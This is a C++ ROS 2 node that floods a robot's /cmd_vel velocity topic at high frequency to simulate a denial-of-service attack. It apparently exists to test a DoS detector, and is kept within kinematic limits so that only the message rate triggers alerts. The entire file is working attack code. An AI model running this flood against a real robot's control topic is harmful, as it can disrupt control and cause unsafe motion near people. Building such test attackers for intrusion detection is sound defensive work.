// =============================================================================
// dos_attack_node.cpp — Floods /cmd_vel at high frequency to simulate DoS
// =============================================================================

#include <rclcpp/rclcpp.hpp>
#include <geometry_msgs/msg/twist.hpp>
#include <chrono>
#include <random>

using namespace std::chrono_literals;

class DosAttackNode : public rclcpp::Node
{
public:
    DosAttackNode() : Node("dos_attack_node"), gen_(std::random_device{}())
    {
        declare_parameter("frequency_hz", 500);   // Attack frequency
        declare_parameter("duration_sec", 10.0);   // How long to attack
        declare_parameter("randomize", true);       // Random or fixed data

        int freq = get_parameter("frequency_hz").as_int();
        duration_ = get_parameter("duration_sec").as_double();
        randomize_ = get_parameter("randomize").as_bool();

        pub_ = create_publisher<geometry_msgs::msg::Twist>("/cmd_vel", 10);

        auto period = std::chrono::microseconds(1000000 / freq);
        timer_ = create_wall_timer(period,
            std::bind(&DosAttackNode::attack, this));

        start_time_ = std::chrono::steady_clock::now();

        RCLCPP_WARN(get_logger(),
            "=== DoS ATTACK STARTED === Flooding /cmd_vel at %d Hz for %.1f sec",
            freq, duration_);
    }

private:
    void attack()
    {
        auto elapsed = std::chrono::duration<double>(
            std::chrono::steady_clock::now() - start_time_).count();

        if (elapsed > duration_) {
            RCLCPP_WARN(get_logger(),
                "=== DoS ATTACK COMPLETE === Sent %zu messages", msg_count_);
            timer_->cancel();
            rclcpp::shutdown();
            return;
        }

        auto msg = geometry_msgs::msg::Twist();
        if (randomize_) {
            // Stay within kinematic bounds so only the RATE triggers DoS detection,
            // not individual message values triggering rogue kinematics alerts
            std::uniform_real_distribution<double> lin_dist(-0.5, 0.5);
            std::uniform_real_distribution<double> ang_dist(-1.0, 1.0);
            msg.linear.x  = lin_dist(gen_);
            msg.angular.z = ang_dist(gen_);
        } else {
            msg.linear.x  = 0.1;
            msg.angular.z = 0.1;
        }

        pub_->publish(msg);
        msg_count_++;
    }

    rclcpp::Publisher<geometry_msgs::msg::Twist>::SharedPtr pub_;
    rclcpp::TimerBase::SharedPtr timer_;
    std::chrono::steady_clock::time_point start_time_;
    double duration_;
    bool randomize_;
    size_t msg_count_ = 0;
    std::mt19937 gen_;
};

int main(int argc, char* argv[])
{
    rclcpp::init(argc, argv);
    rclcpp::spin(std::make_shared<DosAttackNode>());
    rclcpp::shutdown();
    return 0;
}
